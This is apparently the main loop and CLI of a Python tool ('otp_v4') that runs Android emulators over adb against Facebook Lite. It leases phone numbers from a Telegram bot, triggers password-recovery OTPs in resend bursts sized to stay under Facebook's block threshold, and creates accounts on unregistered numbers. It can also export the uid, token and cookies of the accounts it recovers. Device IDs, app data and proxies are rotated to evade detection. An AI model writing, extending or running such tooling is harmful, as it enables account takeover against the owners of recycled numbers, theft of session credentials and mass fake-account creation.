                        row["status"] = "account"
                        store_account(rec, row)
                    else:
                        row["status"] = "otp-only"
                return row
            if resends >= cfg["max_resends"]:
                break
            log(f"{self.tag} {phone} resend {resends + 1}")
            self.resend()
            resends += 1
        row.update(status="otp-timeout", resends=resends)
        return row

# ------------------------------------------------------------------ workers
def _reset_device(dev: Device) -> None:
    """Deeper reset between numbers (identity rotation itself lives in server/emu)."""
    log(f"{dev.tag} device reset")
    for pkg in ("com.facebook.lite", "mark.via.gp"):
        L.adb(dev.s, "shell", f"pm clear {pkg}")
    L.adb(dev.s, "shell", "am force-stop com.facebook.lite")


def worker(dev: Device, session: str, stop: threading.Event, quota: int, cfg: dict) -> None:
    from tg_numbers import TgNumbers
    try:
        from emu.proxy_hold import ensure_clean_unless_held
        ensure_clean_unless_held(dev.s)
    except Exception:                                          # noqa: BLE001
        pass
    if cfg.get("broker"):
        tg = BrokerTG(cfg["broker"])
        log(f"[{session}] using TG broker {cfg['broker']}")
    else:
        tg = TgNumbers(session=session, service=cfg["service"], country=cfg["country"],
                       mode=cfg["mode"], count=1, log=lambda m: log(f"[{session}] {m}"))
    seen = used_read()
    while not stop.is_set():
        with LOCK:
            if quota and OK_COUNT[0] >= quota:
                break

        # ---- lease: resume an unfinished number before asking the bot for a new one
        lease = lease_read().get(dev.s) or {}
        resumed = False
        if lease.get("number"):
            age = time.time() - float(lease.get("since") or 0)
            if age > LEASE_MAX_AGE:
                log(f"[{session}] dropped stale lease {lease['number']} ({age / 60:.0f} min old)")
                lease_clear(dev.s)
                lease = {}
            else:
                resumed = True
                phone = lease["number"]
                full = lease.get("full") or re.sub(r"\D", "", phone)
                since = float(lease.get("since") or time.time())
                state_hint = lease.get("state") or "send-code"
                log(f"[{session}] resuming {phone} on {dev.tag} "
                    f"({state_hint}, {age:.0f}s old)")

        if not resumed:
            try:
                d = tg.get_number()
            except Exception as exc:                       # noqa: BLE001
                log(f"[{session}] no number: {str(exc)[:120]}")
                time.sleep(20)
                continue
            phone = d["number"]
            full = d.get("full_number") or re.sub(r"\D", "", phone)
            if phone in seen and not cfg["no_ledger"]:
                log(f"[{session}] {phone} already used — asking for another")
                continue
            since = time.time()
            state_hint = ""
            lease_set(dev.s, session, phone, full, state="assigned", since=since)
            with LOCK:
                TRIED[0] += 1
                seen.add(phone)
            used_add(phone)
            log(f"[{session}] {phone} ({dev.tag})")

        cfg = dict(cfg)
        cfg["session"] = session
        if cfg.get("rotate_every"):
            with LOCK:
                TRIED[0] += 0
            n_done = len(_read(OUT, {}).get("rows", []))
            if n_done and n_done % cfg["rotate_every"] == 0:
                dev.rotate_identity()
        lease_patch(dev.s, state="working")
        try:
            row = dev.run_one(phone, full, tg, cfg, since=since, resume_state=state_hint)
        except Exception as exc:                           # noqa: BLE001
            row = {"phone": phone, "status": f"error:{type(exc).__name__}",
                   "ts": int(time.time())}
        row.update(account=session, device=dev.s)
        add_row(**row)
        if row.get("status") == "ok":
            with LOCK:
                OK_COUNT[0] += 1

        if stop.is_set():
            # stopping mid-number keeps the lease: the OTP may still arrive for it
            lease_patch(dev.s, state=row.get("state") or "paused")
            log(f"[{session}] stop requested — keeping lease {phone} for the next run")
            break

        try:
            tg.done(full)
        except Exception:                                  # noqa: BLE001
            pass
        lease_clear(dev.s)
        if cfg["reset"] == "device":
            _reset_device(dev)
        time.sleep(cfg["pacing"])


# --------------------------------------------------------------------- main
def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--devices", default="", help="comma list of adb serials (one worker each)")
    ap.add_argument("--accounts", default="all", help="tg sessions (comma), one per worker")
    ap.add_argument("--service", default="FB NEW CREATE")
    ap.add_argument("--country", default="Italy New Create")
    ap.add_argument("--mode", choices=["get", "bulk"], default="get")
    ap.add_argument("--workers", type=int, default=0)
    ap.add_argument("--creators", type=int, default=0,
                    help="parallel slots; clamped to the number of devices given")
    ap.add_argument("--reset", choices=["app", "device", "none"], default="app")
    ap.add_argument("--first-wait", type=float, default=FIRST_WAIT)
    ap.add_argument("--resend-every", type=float, default=RESEND_EVERY)
    ap.add_argument("--max-wait", type=float, default=MAX_WAIT)
    ap.add_argument("--max-resends", type=int, default=MAX_RESENDS)
    ap.add_argument("--pacing", type=float, default=6.0)
    ap.add_argument("--max-otp", type=int, default=0, help="stop after N codes (0 = until stopped)")
    ap.add_argument("--no-ledger", action="store_true")
    ap.add_argument("--numbers", default="", help="skip the bot: comma list of numbers")
    ap.add_argument("--proxy-pool", action="store_true",
                    help="attached one pool proxy per worker through the local relay")
    ap.add_argument("--rotate-every", type=int, default=0,
                    help="0 = never; N = new ANDROID_ID + fresh app/GAID data every N numbers")
    ap.add_argument("--parent-pid", type=int, default=0,
                    help="exit when this pid dies (the dashboard) so no orphan holds a TG session")
    ap.add_argument("--broker", default="",
                    help="http://127.0.0.1:8099 — share the TG sessions across more workers than sessions")
    ap.add_argument("--otp-only", action="store_true",
                    help="forgot→number→code screen→resend burst→store number+OTP; no signup, no recovery")
    ap.add_argument("--burst", type=int, default=2, help="resend taps (FB blocks after ~2)")
    ap.add_argument("--burst-gap", type=float, default=2.0, help="seconds between burst taps")
    ap.add_argument("--tail-wait", type=float, default=8.0, help="silent wait after the burst")
    ap.add_argument("--fallback", choices=["none", "signup"], default="none",
                    help="on a never-registered number, run CREATE NEW ACCOUNT with the same number")
    ap.add_argument("--recover", action="store_true",
                    help="after the OTP, walk to a logged-in app and export uid/token/cookies")
    ap.add_argument("--fresh", action="store_true",
                    help="wipe the previous run's rows/ledger before starting (panel Start does this)")
    a = ap.parse_args()

    cfg = {"service": a.service, "country": a.country, "mode": a.mode,
           "first_wait": a.first_wait, "resend_every": a.resend_every,
           "max_wait": a.max_wait, "max_resends": a.max_resends,
           "reset": a.reset, "pacing": a.pacing, "no_ledger": a.no_ledger,
           "recover": a.recover, "fallback": ("none" if a.otp_only else a.fallback),
           "proxy_pool": a.proxy_pool, "otp_only": a.otp_only,
           "burst": a.burst, "burst_gap": a.burst_gap, "tail_wait": a.tail_wait,
           "broker": a.broker, "rotate_every": max(0, a.rotate_every)}

    if not a.devices.strip():
        log("--devices is required (e.g. 172.17.0.3:5555). One worker per device.")
        return 2
    devs = [Device(x.strip()) for x in a.devices.split(",") if x.strip()]
    if len({d.s for d in devs}) != len(devs):
        log("duplicate serial in --devices — one worker per device only")
        return 2

    if a.accounts.strip().lower() in ("", "all", "*"):
        sessions = [p.stem for p in sorted((ROOT / "data" / "tg_sessions").glob("tg_*.session"))]
    else:
        sessions = [x.strip() for x in a.accounts.split(",") if x.strip()]
    if not sessions:
        log("no tg sessions found in data/tg_sessions")
        return 2

    STOP.unlink(missing_ok=True)
    if a.fresh:
        for f in (OUT, USED):
            try:
                f.unlink()
            except FileNotFoundError:
                pass
        log("fresh start — previous rows and the number ledger are cleared")
    save(status="running", started_at=int(time.time()), rows=[],
         devices=[d.s for d in devs], sessions=sessions)
    log(f"start devices={[d.s for d in devs]} sessions={sessions} reset={a.reset}")

    stop = threading.Event()
    parent_pid = a.parent_pid or 0

    def watch_parent() -> None:
        """An orphaned worker keeps its telethon session locked → the next run can't pull
        numbers ("no number: timed out"). Die with the dashboard instead."""
        if not parent_pid:
            return
        while not stop.is_set():
            alive = True
            try:
                os.kill(parent_pid, 0)
            except OSError:
                alive = False
            if not alive:
                log("parent (dashboard) is gone — stopping so the TG session is released")
                stop.set()
                break
            time.sleep(3)

    def watch() -> None:
        while not stop.is_set():
            if STOP.exists():
                log("stop flag seen")
                stop.set()
                return
            time.sleep(2)

    # one worker per DEVICE (never two on one slot), sessions round-robin.
    # creators can never exceed the emulators we actually have.
    want = a.creators or a.workers or len(devs)
    n_workers = max(1, min(want, len(devs)))
    if a.creators and a.creators > len(devs):
        log(f"creators={a.creators} clamped to {len(devs)} emulators")
    pairs = [(devs[i], sessions[i % len(sessions)]) for i in range(n_workers)]

    threads = [threading.Thread(target=watch, daemon=True)]
    if parent_pid:
        threads.append(threading.Thread(target=watch_parent, daemon=True))
    for dev, sess in pairs:
        if claim("device", dev.s) is None:
            log(f"device {dev.s} is already used by another otp_v4 run — skipping")
            continue
        if not cfg.get("broker") and claim("session", sess) is None:
            log(f"tg session {sess} is already leased by another otp_v4 run — skipping")
            continue
        threads.append(threading.Thread(target=worker, args=(dev, sess, stop, a.max_otp, cfg),
                                        daemon=True))
    for t in threads:
        t.start()
    try:
        while any(t.is_alive() for t in threads[1:]):
            time.sleep(5)
    except KeyboardInterrupt:
        stop.set()
    stop.set()
    for t in threads:
        t.join(timeout=5)

    fix = save(status="stopped", finished_at=int(time.time()))
    log(f"done tried={TRIED[0]} ok={OK_COUNT[0]} rows={len(fix.get('rows', []))}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
